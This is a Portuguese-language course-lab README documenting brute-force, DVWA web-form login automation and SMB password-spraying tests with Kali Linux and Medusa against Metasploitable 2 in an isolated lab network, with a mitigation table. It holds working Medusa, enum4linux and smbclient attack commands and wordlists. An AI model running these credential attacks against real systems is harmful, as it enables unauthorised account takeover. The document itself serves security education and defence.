# Simulação e Prevenção de Ataques de Força Bruta com Kali Linux e Medusa

![Kali Linux](https://img.shields.io/badge/Kali%20Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Medusa](https://img.shields.io/badge/Ferramenta-Medusa%20v2.3-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-FTP%20Documentado-success?style=for-the-badge)
![Uso Ético](https://img.shields.io/badge/Ambiente-Laboratório%20Controlado-blue?style=for-the-badge)

> **Projeto prático desenvolvido para o desafio da [DIO (Digital Innovation One)](https://www.dio.me/)**, documentando testes controlados de força bruta, automação de login web e *password spraying* com **Kali Linux**, **Medusa**, **Metasploitable 2** e **DVWA**, acompanhados de recomendações práticas de mitigação e defesa.

---

## Sumário

- [Aviso Ético e Escopo](#aviso-ético-e-escopo)
- [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
- [Tecnologias e Ferramentas](#tecnologias-e-ferramentas)
- [Estrutura do Repositório](#estrutura-do-repositório)
- [Arquitetura e Configuração do Ambiente](#arquitetura-e-configuração-do-ambiente)
- [Reconhecimento Inicial](#reconhecimento-inicial)
- [Cenários Executados](#cenários-executados)
  - [1. Força Bruta em FTP](#1-força-bruta-em-ftp)
  - [2. Automação em Formulário Web (DVWA)](#2-automação-em-formulário-web-dvwa)
  - [3. Enumeração de Usuários e Password Spraying em SMB](#3-enumeração-de-usuários-e-password-spraying-em-smb)
- [Matriz de Riscos e Medidas de Mitigação](#matriz-de-riscos-e-medidas-de-mitigação)
- [Aprendizados e Próximos Passos](#aprendizados-e-próximos-passos)
- [Referências](#referências)
- [Autor](#autor)

---

## Aviso Ético e Escopo

> **ATENÇÃO:** Todos os procedimentos descritos neste repositório têm finalidade exclusivamente **educacional e defensiva**, executados em um **laboratório virtual isolado** (*Host-Only Network*) com máquinas deliberadamente vulneráveis (**Metasploitable 2** e **DVWA**).
>
> Executar testes de invasão ou tentativas de força bruta contra sistemas sem autorização explícita do proprietário é ilegal e antiético.

---

## Objetivos de Aprendizagem

- Compreender como funcionam ataques de força bruta e *password spraying* em diferentes serviços (**FTP**, **HTTP/Web** e **SMB**);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de credenciais em ambiente controlado;
- Documentar metodologia, comandos, wordlists e validações de forma técnica e reprodutível;
- Identificar vulnerabilidades comuns de autenticação e propor **medidas eficazes de mitigação e hardening**;
- Organizar evidências e documentação em um portfólio técnico no GitHub.

---

## Tecnologias e Ferramentas

| Categoria | Ferramenta / Recurso | Finalidade |
| :--- | :--- | :--- |
| Virtualização | VirtualBox | Isolamento das VMs em rede interna (*Host-Only*) |
| Máquina Atacante | Kali Linux | Sistema operacional para testes de segurança |
| Máquina Alvo | Metasploitable 2 | Ambiente Linux intencionalmente vulnerável |
| Aplicação Web | DVWA (*Damn Vulnerable Web Application*) | Testes de autenticação em formulário web |
| Conectividade | `ping` | Validação inicial de alcance do IP alvo |
| Reconhecimento | Nmap 7.98 | Descoberta de portas abertas e versões de serviços |
| Enumeração SMB | `enum4linux` / `smbclient` | Enumeração de compartilhamentos e usuários em SMB |
| Auditoria de Credenciais | Medusa v2.3 | Execução modular e paralela de força bruta e *password spraying* |

---

## Estrutura do Repositório

```text
.
├── README.md                      # Documentação principal do projeto
├── LICENSE                        # Licença MIT
├── .gitignore                     # Arquivos ignorados pelo Git
├── docs/
│   ├── comandos_referencia.md     # Guia rápido de comandos utilizados no laboratório
│   └── mitigacoes.md              # Guia detalhado de prevenção e hardening
├── images/
│   ├── README.md                  # Lista de capturas de tela
│   ├── 01-ping-conectividade.png  # Teste de conectividade com ping (-c 3)
│   ├── 02-nmap-recon.png          # Varredura Nmap nas portas 21, 22, 80, 445 e 139
│   ├── 03-ftp-medusa.jpg          # Criação das wordlists e ataque FTP com Medusa
│   └── 04-ftp-login.png           # Validação manual do login FTP (msfadmin)
└── wordlists/
    ├── README.md                  # Explicação sobre as wordlists de estudo
    ├── users.txt                  # Lista de usuários utilizada no teste FTP
    ├── pass.txt                   # Lista de senhas utilizada no teste FTP
    └── spray_passwords.txt        # Lista curta para simulação de password spraying
```

---

## Arquitetura e Configuração do Ambiente

As duas máquinas virtuais foram configuradas no **VirtualBox** utilizando uma rede **Host-Only** (`192.168.56.0/24`), garantindo isolamento entre o laboratório e a rede externa.

```mermaid
flowchart LR
    Host["Máquina Host<br/>(VirtualBox - Rede Host-Only)"]
    Kali["Kali Linux<br/>Atacante<br/>IP: 192.168.56.x"]
    Target["Metasploitable 2<br/>Alvo (FTP / SSH / HTTP / SMB)<br/>IP: 192.168.56.101"]

    Host --- Kali
    Host --- Target
    Kali -- "ping / Nmap / Medusa<br/>(Portas 21, 22, 80, 139, 445)" --> Target
```

### Tabela de Endereçamento

| Máquina Virtual | Função | Rede (VirtualBox) | Endereço IP |
| :--- | :--- | :--- | :--- |
| **Kali Linux** | Atacante / Auditoria | Host-Only | Rede `192.168.56.0/24` |
| **Metasploitable 2** | Alvo (FTP, SSH, DVWA, SMB) | Host-Only | `192.168.56.101` |

---

## Reconhecimento Inicial

### 1. Teste de conectividade (`ping`)

O primeiro passo foi enviar **3 pacotes ICMP** para confirmar se o host alvo estava acessível na rede interna:

```bash
ping -c 3 192.168.56.101
```

**Resultado:** `3 packets transmitted, 3 received, 0% packet loss` (`ttl=64`, `rtt min/avg/max = 0.515/6.862/19.521 ms`), confirmando conectividade direta com a VM alvo.

![Teste de conectividade com ping -c 3](images/01-ping-conectividade.png)

### 2. Varredura de portas conhecidas (`nmap`)

Com o IP acessível, executamos o **Nmap** com detecção de versões (`-sV`) nas portas mais comuns do laboratório (`21, 22, 80, 445, 139`):

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

**Serviços identificados (Nmap 7.98 — latência `0.0010s`, duração `12.24s`):**

| Porta | Estado | Serviço | Versão Detectada |
| :--- | :--- | :--- | :--- |
| `21/tcp` | `open` | `ftp` | `vsftpd 2.3.4` |
| `22/tcp` | `open` | `ssh` | `OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)` |
| `80/tcp` | `open` | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |
| `445/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |

Sistema operacional identificado pelo Nmap: `Unix, Linux` (`cpe:/o:linux:linux_kernel`).

![Varredura Nmap nas portas 21, 22, 80, 445 e 139](images/02-nmap-recon.png)

---

## Cenários Executados

### 1. Força Bruta em FTP

**Objetivo:** Confirmar a disponibilidade do serviço FTP na porta `21`, preparar listas de usuários e senhas (`.txt`) e automatizar tentativas de autenticação com o **Medusa** para validar o impacto de credenciais fracas.

#### Etapa A — Verificação do serviço FTP

Antes do ataque, é possível testar o serviço executando `ftp` seguido do IP do alvo:

```bash
ftp 192.168.56.101
```

Quando o serviço está disponível, ele retorna o banner `220 (vsFTPd 2.3.4)` e solicita login/senha, confirmando a possibilidade de conexão.

#### Etapa B — Criação das wordlists (`.txt`)

Em seguida, criamos dois arquivos de texto — um com possíveis usuários (`users.txt`) e outro com possíveis senhas (`pass.txt`):

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Os mesmos arquivos estão versionados neste repositório em [`wordlists/users.txt`](./wordlists/users.txt) e [`wordlists/pass.txt`](./wordlists/pass.txt).

> **Observação:** Em ambas as abordagens (com validação manual via `ftp` ou de forma automatizada com o **Medusa**), o teste parte dessas listas de possíveis logins e senhas.

#### Etapa C — Execução do ataque com Medusa

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Detalhamento das flags utilizadas:**
- `-h 192.168.56.101` — endereço IP da máquina alvo;
- `-U users.txt` — arquivo `.txt` com a lista de usuários;
- `-P pass.txt` — arquivo `.txt` com a lista de senhas;
- `-M ftp` — módulo/protocolo alvo (FTP);
- `-t 6` — quantidade de **threads simultâneas** (6 conexões em paralelo para acelerar os testes).

**Resultado obtido (Medusa v2.3):**

```text
2026-12-19 18:10:58 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Criação das wordlists e execução do Medusa no módulo FTP](images/03-ftp-medusa.jpg)

#### Etapa D — Validação de acesso no FTP

Com as credenciais retornadas pelo Medusa, realizamos a conexão manual para confirmar o acesso:

```bash
ftp 192.168.56.101
```

- **Usuário validado:** `msfadmin`
- **Senha validada:** `msfadmin`
- **Resposta do servidor:** `230 Login successful.` → `Remote system type is UNIX.` → prompt `ftp>` aberto.

![Validação manual de login FTP com sucesso](images/04-ftp-login.png)

> **Impacto:** Uma vez autenticado, o atacante obtém acesso aos recursos permitidos àquela conta via FTP (podendo visualizar, baixar ou enviar arquivos). Dependendo da hierarquia e dos privilégios do usuário comprometido — ou de falhas em versões legadas como `vsftpd 2.3.4` — o acesso pode evoluir para um nível elevado de controle sobre o sistema.

---

### 2. Automação em Formulário Web (DVWA)

> *Seção pronta para receber suas evidências/resultados específicos do DVWA (se realizados na aula).*

**Objetivo:** Automatizar tentativas de login no módulo *Brute Force* do **DVWA** (nível de segurança `low`) usando o módulo `web-form` do Medusa.

**Preparação:**
1. Acessar `http://192.168.56.101/dvwa/` pelo navegador e autenticar no DVWA;
2. Definir o nível de segurança em **Low** (*DVWA Security*);
3. Copiar o cookie de sessão (`PHPSESSID`) nas ferramentas de desenvolvedor do navegador (F12 → *Application/Storage → Cookies*).

**Comando de referência:**

```bash
medusa -h 192.168.56.101 \
       -u admin \
       -P wordlists/pass.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect." \
       -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low"
```

> **Dica técnica:** Confira todos os parâmetros aceitos pela sua versão local do módulo com `medusa -M web-form -q`.

---

### 3. Enumeração de Usuários e Password Spraying em SMB

> *Seção pronta para receber suas evidências/resultados específicos de SMB (se realizados na aula).*

**Objetivo:** Enumerar usuários no serviço SMB (`139`/`445` — `Samba smbd 3.X - 4.X`) e executar *password spraying* com uma lista curta de senhas comuns.

**Comandos de referência:**

```bash
# Etapa A — Enumeração de usuários
enum4linux -U 192.168.56.101

# Alternativa para listar compartilhamentos sem autenticação
smbclient -L //192.168.56.101 -N

# Etapa B — Password spraying com Medusa
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/spray_passwords.txt -M smbnt -t 2

# Etapa C — Validação manual
smbclient -L //192.168.56.101 -U <USUARIO_ENCONTRADO>
```

> **Diferença prática:** Enquanto a força bruta tradicional testa *muitas senhas em um usuário*, o **password spraying** testa *poucas senhas comuns em muitos usuários*, buscando contornar políticas simples de bloqueio de conta (*account lockout*).

---

## Matriz de Riscos e Medidas de Mitigação

| Cenário | Vulnerabilidade / Risco | Impacto | Principais Mitigações |
| :--- | :--- | :--- | :--- |
| **FTP (Porta 21)** | Credenciais fracas (`msfadmin`/`msfadmin`), ausência de limite de tentativas, serviço legado (`vsftpd 2.3.4`) e tráfego em texto claro | Alto — acesso a arquivos, possível comprometimento conforme privilégios e captura de credenciais na rede | Substituir por **SFTP/FTPS**, atualizar/remover serviços legados, exigir senhas fortes, bloquear tentativas repetidas (*Fail2ban*) e restringir acesso via firewall/VPN |
| **DVWA / Web Form (Porta 80)** | Ausência de *rate limiting*, CAPTCHA, bloqueio temporário e MFA; uso de método `GET` (expondo senha na URL/logs) | Alto — comprometimento de contas web e exposição de senhas em logs | Usar **`POST` + HTTPS**, implementar *rate limiting*, bloqueio progressivo, MFA, proteção CSRF e políticas de senha forte |
| **SMB (Portas 139/445)** | Enumeração anônima de usuários, compartilhamentos expostos e senhas reutilizadas/fracas | Crítico — movimentação lateral e acesso indevido a recursos internos | Desabilitar SMBv1 e sessões nulas (*null sessions*), ativar **SMB Signing**, restringir portas 139/445 à rede interna, aplicar menor privilégio e monitorar eventos de logon |

Para recomendações técnicas aprofundadas, consulte [`docs/mitigacoes.md`](./docs/mitigacoes.md).

---

## Aprendizados e Próximos Passos

**Principais aprendizados:**
- Fluxo estruturado de auditoria em laboratório: validação de conectividade (`ping`) → reconhecimento de portas e versões (`nmap`) → confirmação do serviço → criação de wordlists → teste automatizado (`medusa`) → validação manual do acesso;
- Impacto real de credenciais padrão/fracas (`msfadmin:msfadmin`) em serviços expostos sem limite de tentativas;
- Como o uso de threads (`-t 6`) acelera testes de força bruta contra serviços sem proteção;
- Por que a defesa eficaz depende de **defesa em profundidade**: senhas fortes + MFA + *rate limiting* + atualização de serviços + monitoramento + segmentação de rede.

**Possíveis evoluções futuras:**
- Documentar os testes e prints de **DVWA** e **SMB**;
- Configurar **Fail2ban** no alvo e repetir o teste de força bruta para validar o bloqueio;
- Capturar o tráfego FTP no **Wireshark** para demonstrar a exposição de credenciais em texto claro e comparar com **SFTP**.

---

## Referências

- [Slide DIO — Criando um Ataque Brute Force de senhas com Medusa e Kali Linux](https://hermes.dio.me/files/assets/2dd3d3ad-b7e5-4325-8d1d-ddd8e7205fea.pdf)
- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Medusa — Repositório Oficial (GitHub)](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)

---

## Autor

**Patrick Machado dos Santos**

[![GitHub](https://img.shields.io/badge/GitHub-stizie-100000?style=flat&logo=github&logoColor=white)](https://github.com/stizie)

Projeto sob a licença [MIT](./LICENSE).
